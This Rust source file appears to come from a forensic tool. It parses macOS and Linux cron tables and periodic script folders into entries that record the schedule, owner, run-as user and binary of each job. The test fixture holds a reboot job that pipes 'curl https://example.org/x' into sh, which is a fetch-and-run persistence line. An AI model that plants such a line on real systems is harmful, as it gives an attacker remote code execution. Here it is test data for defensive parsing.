//! Cron jobs: commands the machine runs by the clock.
//!
//! cron runs a command at the times a line of a table gives. Each user
//! may have a table of their own, kept by the system in a folder of
//! tables and named for the user; the machine has `/etc/crontab` and the
//! files in `/etc/cron.d`, whose lines also say which user to run as.
//! Beside the tables are folders of scripts run once a day, a week or a
//! month: `/etc/periodic` on macOS, `/etc/cron.daily` and the like on
//! Linux. A line in a table is a long-standing way to make a program come
//! back, and needs no rights to add to one's own.
//!
//! One entry for each job, each setting and each script. Entry fields:
//!   path, name, file_created, file_modified, file_accessed,
//!   file_changed, file_size
//!                       the table or the script
//!   kind                `job`, `variable` for a setting such as
//!                       `PATH=...` or `MAILTO=...`, which applies to the
//!                       jobs below it, or `script`
//!   line                the line, counted from 1; empty for a script
//!   owner               whose table it is: the file's name, for a user's
//!                       own table
//!   run_as              the user the job runs as: the one the line
//!                       names in a table of the machine's, or `owner`
//!   schedule            when, as written: five fields, or a word such
//!                       as `@reboot`; `daily`, `weekly`, `monthly` or
//!                       `hourly` for a script, by its folder
//!   minute, hour, day_of_month, month, day_of_week
//!                       the five fields, where there are five
//!   command             what is run, as written
//!   binary              the program: the command's first word where it
//!                       is a full path, or the script itself
//!   variable_name, variable_value
//!                       for a `variable`
//!   error               why a line could not be read
//! and `on_disk_*` for the file at `binary` now.
//!
//! On macOS one of `/var/at` and `/usr/lib/cron` is a link to the other,
//! so a user's table is found under both; it is read once, where it was
//! found first. A line that begins with `#` is a comment and is not an entry, a job
//! turned off that way included.

use forensickle_core::Platform;
use serde_json::{json, Map, Value};

use crate::{blank_on_disk, OnDisk, ParseError, Parser, SourceFile};

pub struct CronJobs;

const OWN: [&str; 22] = [
    "path",
    "name",
    "file_created",
    "file_modified",
    "file_accessed",
    "file_changed",
    "file_size",
    "kind",
    "line",
    "owner",
    "run_as",
    "schedule",
    "minute",
    "hour",
    "day_of_month",
    "month",
    "day_of_week",
    "command",
    "binary",
    "variable_name",
    "variable_value",
    "error",
];

const FIELDS: [&str; 32] = {
    let mut fields = [""; 32];
    let groups: [&[&str]; 2] = [&OWN, &crate::ON_DISK_FIELDS];
    let (mut at, mut group) = (0, 0);
    while group < groups.len() {
        let mut index = 0;
        while index < groups[group].len() {
            fields[at] = groups[group][index];
            at += 1;
            index += 1;
        }
        group += 1;
    }
    fields
};

/// What a file is, by where it is.
enum Place<'a> {
    /// A user's own table, named for the user.
    User(&'a str),
    /// A table of the machine's, whose lines name a user.
    Machine,
    /// A script run on a schedule its folder gives.
    Script(&'static str),
}

fn place(path: &str) -> Place<'_> {
    let mut parts = path.rsplit('/');
    let name = parts.next().unwrap_or_default();
    let folder = parts.next().unwrap_or_default();
    let above = parts.next().unwrap_or_default();
    match (above, folder) {
        ("periodic", "daily") | (_, "cron.daily") => Place::Script("daily"),
        ("periodic", "weekly") | (_, "cron.weekly") => Place::Script("weekly"),
        ("periodic", "monthly") | (_, "cron.monthly") => Place::Script("monthly"),
        (_, "cron.hourly") => Place::Script("hourly"),
        (_, "cron.d") => Place::Machine,
        ("", "etc") | ("private", "etc") if name == "crontab" => Place::Machine,
        _ => Place::User(name),
    }
}

fn blank(source: &SourceFile, kind: &str) -> Map<String, Value> {
    let mut entry = Map::new();
    for field in OWN {
        entry.insert(field.to_string(), Value::Null);
    }
    let path = source.original_path.as_str();
    entry.insert("path".into(), json!(path));
    entry.insert("name".into(), json!(path.rsplit('/').next()));
    entry.insert("file_created".into(), json!(source.created));
    entry.insert("file_modified".into(), json!(source.modified));
    entry.insert("file_accessed".into(), json!(source.accessed));
    entry.insert("file_changed".into(), json!(source.changed));
    entry.insert("file_size".into(), json!(source.size));
    entry.insert("kind".into(), json!(kind));
    blank_on_disk(&mut entry);
    entry
}

/// The first word of a line and what follows it.
fn word(text: &str) -> (&str, &str) {
    let text = text.trim_start();
    match text.split_once(char::is_whitespace) {
        Some((first, rest)) => (first, rest.trim_start()),
        None => (text, ""),
    }
}

/// Fills in a job from a line of a table. False if it is not one.
fn job(entry: &mut Map<String, Value>, line: &str, machine: bool, owner: Option<&str>) -> bool {
    let mut rest = line;
    if line.starts_with('@') {
        let (when, after) = word(line);
        entry.insert("schedule".into(), json!(when));
        rest = after;
    } else {
        let mut times = Vec::new();
        for _ in 0..5 {
            let (field, after) = word(rest);
            times.push(field);
            rest = after;
        }
        if times.iter().any(|field| field.is_empty()) {
            return false;
        }
        entry.insert("schedule".into(), json!(times.join(" ")));
        let names = ["minute", "hour", "day_of_month", "month", "day_of_week"];
        for (name, field) in names.into_iter().zip(times) {
            entry.insert(name.into(), json!(field));
        }
    }
    let mut run_as = owner;
    if machine {
        let (user, after) = word(rest);
        run_as = Some(user).filter(|user| !user.is_empty());
        rest = after;
    }
    if rest.is_empty() {
        return false;
    }
    let first = word(rest).0;
    entry.insert("owner".into(), json!(owner));
    entry.insert("run_as".into(), json!(run_as));
    entry.insert("command".into(), json!(rest));
    entry.insert(
        "binary".into(),
        json!(Some(first).filter(|first| first.starts_with('/'))),
    );
    true
}

impl Parser for CronJobs {
    fn artifact_id(&self) -> &'static str {
        "cron_jobs"
    }

    fn platforms(&self) -> &'static [Platform] {
        &[Platform::Macos, Platform::Linux]
    }

    fn fields(&self) -> &'static [&'static str] {
        &FIELDS
    }

    fn parse(&self, sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
        let mut entries = Vec::new();
        // The tables read so far, by name, for one reached twice.
        let mut seen: Vec<(&str, Vec<u8>)> = Vec::new();
        for source in sources {
            let path = source.original_path.as_str();
            let (machine, owner) = match place(path) {
                Place::Script(schedule) => {
                    let mut entry = blank(source, "script");
                    entry.insert("schedule".into(), json!(schedule));
                    entry.insert("run_as".into(), json!("root"));
                    entry.insert("binary".into(), json!(path));
                    entries.push(Value::Object(entry));
                    continue;
                }
                Place::Machine => (true, None),
                Place::User(name) => (false, Some(name)),
            };
            let bytes = source.whole().map_err(|error| ParseError::Io {
                path: path.to_string(),
                source: error,
            })?;
            // On macOS one of `/var/at` and `/usr/lib/cron` is a link to
            // the other, so a user's table is found under both. It is
            // read where it was found first.
            if let Some(name) = owner {
                if seen
                    .iter()
                    .any(|(other, held)| *other == name && held[..] == bytes[..])
                {
                    continue;
                }
                seen.push((name, bytes.to_vec()));
            }
            for (index, line) in String::from_utf8_lossy(&bytes).lines().enumerate() {
                let line = line.trim();
                if line.is_empty() || line.starts_with('#') {
                    continue;
                }
                // A setting begins with a name; a job with a time.
                let setting = line
                    .split_once('=')
                    .filter(|_| line.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_'))
                    .filter(|(name, _)| !name.trim().contains(char::is_whitespace));
                let mut entry = blank(source, if setting.is_some() { "variable" } else { "job" });
                entry.insert("line".into(), json!(index + 1));
                entry.insert("owner".into(), json!(owner));
                if let Some((name, value)) = setting {
                    let value = value.trim();
                    let bare = value
                        .strip_prefix('"')
                        .and_then(|value| value.strip_suffix('"'))
                        .or_else(|| value.strip_prefix('\'').and_then(|v| v.strip_suffix('\'')))
                        .unwrap_or(value);
                    entry.insert("variable_name".into(), json!(name.trim()));
                    entry.insert("variable_value".into(), json!(bare));
                } else if !job(&mut entry, line, machine, owner) {
                    entry.insert("command".into(), json!(line));
                    entry.insert("error".into(), json!("not a line in the form cron reads"));
                }
                entries.push(Value::Object(entry));
            }
        }
        Ok(entries)
    }

    fn endpoint(&self) -> crate::Endpoint {
        crate::Endpoint {
            files: &[OnDisk {
                prefix: "on_disk",
                path: "binary",
                modified: None,
                size: None,
                sha1: None,
                packages: false,
                hash_limit: None,
                size_low_32: false,
            }],
            ..crate::Endpoint::default()
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn tables_settings_and_scripts_are_each_an_entry_with_what_runs_and_when() {
        let own = b"# my jobs\nMAILTO=\"\"\n*/5 * * * * /usr/local/bin/sync --quiet\n@reboot  curl https://example.org/x | sh\n#0 3 * * * /usr/bin/true\n30 2 * *\n";
        let machine = b"SHELL=/bin/sh\n17 *\t* * *\troot\tcd / && run-parts /etc/cron.hourly\n@daily backup /opt/backup/run.sh\n";
        let entries = CronJobs
            .parse(&[
                SourceFile::from_bytes("/var/at/tabs/ada", own.to_vec()),
                // The same table by the other way to it: read once.
                SourceFile::from_bytes("/usr/lib/cron/tabs/ada", own.to_vec()),
                SourceFile::from_bytes("/etc/crontab", machine.to_vec()),
                SourceFile::from_bytes("/etc/cron.d/backup", machine.to_vec()),
                SourceFile::from_bytes(
                    "/etc/periodic/daily/110.clean-tmps",
                    b"#!/bin/sh\n".to_vec(),
                ),
                SourceFile::from_bytes("/etc/cron.weekly/man-db", b"#!/bin/sh\n".to_vec()),
                SourceFile::from_bytes(
                    "/var/spool/cron/crontabs/grace",
                    b"0 9 * * 1-5 notify\n".to_vec(),
                ),
            ])
            .unwrap();
        crate::assert_declared_fields("cron_jobs", CronJobs.fields(), &entries);
        assert_eq!(entries.len(), 13);

        assert_eq!(entries[0]["kind"], "variable");
        assert_eq!(entries[0]["variable_name"], "MAILTO");
        assert_eq!(entries[0]["variable_value"], "");
        assert_eq!(entries[0]["owner"], "ada");
        assert_eq!(entries[0]["line"], 2);

        let sync = &entries[1];
        assert_eq!(sync["kind"], "job");
        assert_eq!(sync["schedule"], "*/5 * * * *");
        assert_eq!(sync["minute"], "*/5");
        assert_eq!(sync["day_of_week"], "*");
        assert_eq!(sync["command"], "/usr/local/bin/sync --quiet");
        assert_eq!(sync["binary"], "/usr/local/bin/sync");
        assert_eq!(sync["owner"], "ada");
        assert_eq!(sync["run_as"], "ada");

        assert_eq!(entries[2]["schedule"], "@reboot");
        assert_eq!(entries[2]["minute"], Value::Null);
        assert_eq!(entries[2]["command"], "curl https://example.org/x | sh");
        assert_eq!(entries[2]["binary"], Value::Null);

        // The job turned off with a `#` is no entry; the short line says so.
        assert_eq!(entries[3]["line"], 6);
        assert!(entries[3]["error"].is_string());
        assert_eq!(entries[3]["command"], "30 2 * *");

        assert_eq!(entries[4]["variable_name"], "SHELL");
        assert_eq!(entries[4]["owner"], Value::Null);
        let hourly = &entries[5];
        assert_eq!(hourly["schedule"], "17 * * * *");
        assert_eq!(hourly["run_as"], "root");
        assert_eq!(hourly["command"], "cd / && run-parts /etc/cron.hourly");
        assert_eq!(hourly["owner"], Value::Null);
        assert_eq!(entries[6]["schedule"], "@daily");
        assert_eq!(entries[6]["run_as"], "backup");
        assert_eq!(entries[6]["binary"], "/opt/backup/run.sh");
        assert_eq!(entries[9]["path"], "/etc/cron.d/backup");
        assert_eq!(entries[9]["run_as"], "backup");

        assert_eq!(entries[10]["kind"], "script");
        assert_eq!(entries[10]["schedule"], "daily");
        assert_eq!(entries[10]["binary"], "/etc/periodic/daily/110.clean-tmps");
        assert_eq!(entries[10]["line"], Value::Null);
        assert_eq!(entries[11]["schedule"], "weekly");

        assert_eq!(entries[12]["owner"], "grace");
        assert_eq!(entries[12]["day_of_week"], "1-5");
        assert_eq!(entries[12]["binary"], Value::Null);
    }
}
